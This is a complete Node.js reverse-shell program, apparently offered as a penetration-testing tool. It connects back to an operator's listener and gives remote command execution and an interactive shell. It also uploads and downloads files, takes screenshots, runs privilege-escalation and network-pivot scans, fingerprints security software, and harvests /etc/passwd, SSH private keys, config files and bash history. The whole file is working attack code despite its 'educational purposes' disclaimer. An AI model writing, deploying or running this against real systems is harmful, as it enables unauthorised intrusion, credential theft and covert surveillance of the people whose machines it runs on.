// Advanced Reverse Shell with Cybersecurity Modules
// WARNING: For authorized penetration testing only (Educational Purposes)

const net = require('net');
const child_process = require('child_process');
const os = require('os');
const fs = require('fs');
const crypto = require('crypto');

class AdvancedReverseShell {
  constructor(config) {
    this.host = config.host || '127.0.0.1';
    this.port = config.port || 4444;
    this.reconnectInterval = config.reconnectInterval || 5000;
    this.socket = null;
    this.shell = null;
    this.systemInfo = {};
  }

  // Core shell functionality
  async connect() {
    try {
      this.socket = net.createConnection(this.port, this.host, () => {
        console.log(`[+] Connected to ${this.host}:${this.port}`);
        this.sendSystemInfo();
      });

      this.socket.on('data', (data) => {
        const cmd = data.toString().trim();
        this.handleCommand(cmd);
      });

      this.socket.on('close', () => this.handleDisconnect());
      this.socket.on('error', (err) => {
        console.error(`[!] Connection error: ${err.message}`);
        this.handleDisconnect();
      });

    } catch (err) {
      console.error(`[!] Initial connection failed: ${err.message}`);
      setTimeout(() => this.connect(), this.reconnectInterval);
    }
  }

  async sendSystemInfo() {
    this.systemInfo = {
      platform: os.platform(),
      arch: os.arch(),
      hostname: os.hostname(),
      userInfo: os.userInfo(),
      networkInterfaces: os.networkInterfaces(),
      privileges: await this.checkPrivileges(),
      securitySoftware: await this.detectSecuritySoftware()
    };
    
    this.socket.write(`\n==== SYSTEM INFO ====\n`);
    this.socket.write(JSON.stringify(this.systemInfo, null, 2) + '\n');
    this.socket.write(`\nWaiting for commands [shell/cmd/pivot/escalate/recon/exit]:\n`);
  }

  // Enhanced command handler
  async handleCommand(cmd) {
    if (!cmd) return;

    switch(cmd.split(' ')[0]) {
      case 'shell':
        this.startInteractiveShell();
        break;
      case 'cmd':
        this.executeCommand(cmd.slice(4));
        break;
      case 'download':
        this.downloadFile(cmd.split(' ')[1]);
        break;
      case 'upload':
        this.uploadFile(cmd.split(' ')[1], cmd.split(' ')[2]);
        break;
      case 'escalate':
        this.attemptPrivilegeEscalation();
        break;
      case 'recon':
        this.runRecon();
        break;
      case 'pivot':
        this.pivotScan(cmd.split(' ')[1]);
        break;
      case 'screenshot':
        this.captureScreenshot();
        break;
      case 'exit':
        this.cleanup();
        process.exit(0);
        break;
      default:
        this.executeCommand(cmd);
    }
  }

  // Privilege escalation module
  async attemptPrivilegeEscalation() {
    const escalationMethods = {
      linux: [
        { 
          cmd: 'sudo -l', 
          check: (output) => output.includes('may run the following commands')
        },
        {
          cmd: 'find / -perm -4000 -type f 2>/dev/null', 
          check: (output) => output.split('\n').length > 1
        },
        {
          cmd: 'uname -a', 
          check: (output) => output.includes('release') 
        }
      ],
      win32: [
        {
          cmd: 'whoami /priv', 
          check: (output) => output.includes('SeDebugPrivilege')
        },
        {
          cmd: 'systeminfo', 
          check: (output) => output.includes('Hotfix(s)')
        }
      ]
    };

    this.socket.write('\n=== PRIVILEGE ESCALATION CHECKS ===\n');
    
    for (const method of escalationMethods[process.platform] || []) {
      try {
        const output = await this.execSync(method.cmd);
        this.socket.write(`\n[+] Checking: ${method.cmd}\n${output}\n`);
        if (method.check(output)) {
          this.socket.write(`[!] Possible escalation vector found via: ${method.cmd}\n`);
        }
      } catch (err) {
        this.socket.write(`[!] Failed check: ${method.cmd}\n`);
      }
    }
    
    this.socket.write('\nEscalation checks completed\n');
  }

  // Network pivoting module
  async pivotScan(subnet) {
    const target = subnet || '192.168.1.0/24';
    this.socket.write(`\n=== NETWORK PIVOT SCAN (${target}) ===\n`);
    
    try {
      let scanCmd;
      if (process.platform === 'win32') {
        scanCmd = `for /l %i in (1,1,254) do ping -n 1 192.168.1.%i | find "Reply"`;
      } else {
        scanCmd = `nmap -sn ${target} -oG - | grep 'Up'`;
      }
      
      const output = await this.execSync(scanCmd);
      this.socket.write(output + '\n');
      this.socket.write('\n[+] Pivot scan completed\n');
    } catch (err) {
      this.socket.write(`[!] Scan failed: ${err.message}\n`);
    }
  }

  // Security software detection
  async detectSecuritySoftware() {
    const checks = {
      linux: [
        'ps aux | grep [a]nti|[a]msi|[e]ndpoint|[s]plunk|[h]ids',
        'cat /etc/issue',
        'sudo systemctl list-units | grep security'
      ],
      win32: [
        'tasklist /SVC | findstr /i "anti virus endpoint defender"',
        'wmic /namespace:\\\\root\\SecurityCenter2 path AntiVirusProduct',
        'reg query "HKLM\\SOFTWARE\\Microsoft\\Windows Defender"'
      ]
    };

    const results = {};
    
    try {
      for (const cmd of checks[process.platform] || []) {
        try {
          results[cmd] = await this.execSync(cmd);
        } catch (err) {
          results[cmd] = `Error: ${err.message}`;
        }
      }
    } catch (err) {
      results.error = `Detection failed: ${err.message}`;
    }
    
    return results;
  }

  // Reconnaissance module
  async runRecon() {
    this.socket.write('\n=== SYSTEM RECONNAISSANCE ===\n');
    
    const cmds = {
      common: [
        'uname -a',
        'whoami',
        'id',
        'env',
        'cat /etc/passwd',
        'netstat -tuln || netstat -ano',
        'arp -a || arp -g',
        'lsof -i || netstat -b'
      ],
      sensitive: [
        'find / -name "id_rsa" -o -name "*.pem" 2>/dev/null',
        'find / -name "*.conf" -o -name "*.cnf" -o -name "*.ini" 2>/dev/null',
        'ls -la ~/.ssh/',
        'cat ~/.bash_history'
      ]
    };
    
    try {
      this.socket.write('\n[+] Basic System Information:\n');
      for (const cmd of cmds.common) {
        try {
          const output = await this.execSync(cmd);
          this.socket.write(`\n${cmd}:\n${output}\n`);
        } catch (err) {
          this.socket.write(`\n[!] Failed: ${cmd}\n`);
        }
      }
      
      this.socket.write('\n[+] Looking for sensitive files:\n');
      for (const cmd of cmds.sensitive) {
        try {
          const output = await this.execSync(cmd);
          if (output.trim().length > 0) {
            this.socket.write(`\n[!] Potential sensitive data found (${cmd}):\n${output}\n`);
          }
        } catch (err) {
          // Ignore expected errors
        }
      }
    } catch (err) {
      this.socket.write(`[!] Recon failed: ${err.message}\n`);
    }
    
    this.socket.write('\n[+] Recon completed\n');
  }

  // Helper functions
  startInteractiveShell() {
    this.shell = child_process.spawn(this.getShellCommand(), [], {
      stdio: ['pipe', 'pipe', 'pipe']
    });

    this.shell.stdout.on('data', (data) => this.socket.write(data));
    this.shell.stderr.on('data', (data) => this.socket.write(data));
    this.shell.on('exit', () => this.socket.write('\nShell session ended\n'));
  }

  async executeCommand(cmd) {
    try {
      const output = await this.execSync(cmd);
      this.socket.write(output + '\n');
    } catch (err) {
      this.socket.write(`[!] Command failed: ${err.message}\n`);
    }
  }

  execSync(cmd) {
    return new Promise((resolve, reject) => {
      child_process.exec(cmd, (err, stdout, stderr) => {
        if (err) {
          return reject(err);
        }
        resolve(stdout || stderr);
      });
    });
  }

  getShellCommand() {
    return process.platform === 'win32' ? 'cmd.exe' : '/bin/bash';
  }

  async downloadFile(filePath) {
    try {
      const data = fs.readFileSync(filePath);
      this.socket.write(`\n=== FILE CONTENT (base64) ===\n${data.toString('base64')}\n`);
    } catch (err) {
      this.socket.write(`[!] Download failed: ${err.message}\n`);
    }
  }

  async uploadFile(remotePath, base64Data) {
    try {
      fs.writeFileSync(remotePath, Buffer.from(base64Data, 'base64'));
      this.socket.write(`[+] File uploaded to ${remotePath}\n`);
    } catch (err) {
      this.socket.write(`[!] Upload failed: ${err.message}\n`);
    }
  }

  async captureScreenshot() {
    try {
      let cmd;
      if (process.platform === 'win32') {
        cmd = 'powershell -command "Add-Type -AssemblyName System.Windows.Forms;[System.Windows.Forms.SendKeys]::SendWait(\"{PRTSC}\");$image = [System.Windows.Forms.Clipboard]::GetImage();if($image){$image.Save(\\\"screenshot.png\\\", [System.Drawing.Imaging.ImageFormat]::Png);}"';
      } else if (process.platform === 'darwin') {
        cmd = 'screencapture screenshot.png';
      } else {
        cmd = 'which import && import -window root screenshot.png || which scrot && scrot screenshot.png';
      }

      await this.execSync(cmd);
      const data = fs.readFileSync('screenshot.png');
      this.socket.write(`\n=== SCREENSHOT ===\n${data.toString('base64')}\n`);
    } catch (err) {
      this.socket.write(`[!] Screenshot failed: ${err.message}\n`);
    }
  }

  handleDisconnect() {
    this.cleanup();
    setTimeout(() => this.connect(), this.reconnectInterval);
  }

  cleanup() {
    if (this.shell) {
      this.shell.kill();
      this.shell = null;
    }
    if (this.socket) {
      this.socket.destroy();
    }
  }
}

// Configuration
const config = {
  host: '127.0.0.1',    // Replace with your listener IP
  port: 4444,           // Replace with your listener port
  reconnectInterval: 5000,
  encryptionKey: 'your-encryption-key' // For future encrypted comms
};

// Main execution
const shell = new AdvancedReverseShell(config);
shell.connect();

// Persistence and error handling
process.on('uncaughtException', () => shell.handleDisconnect());
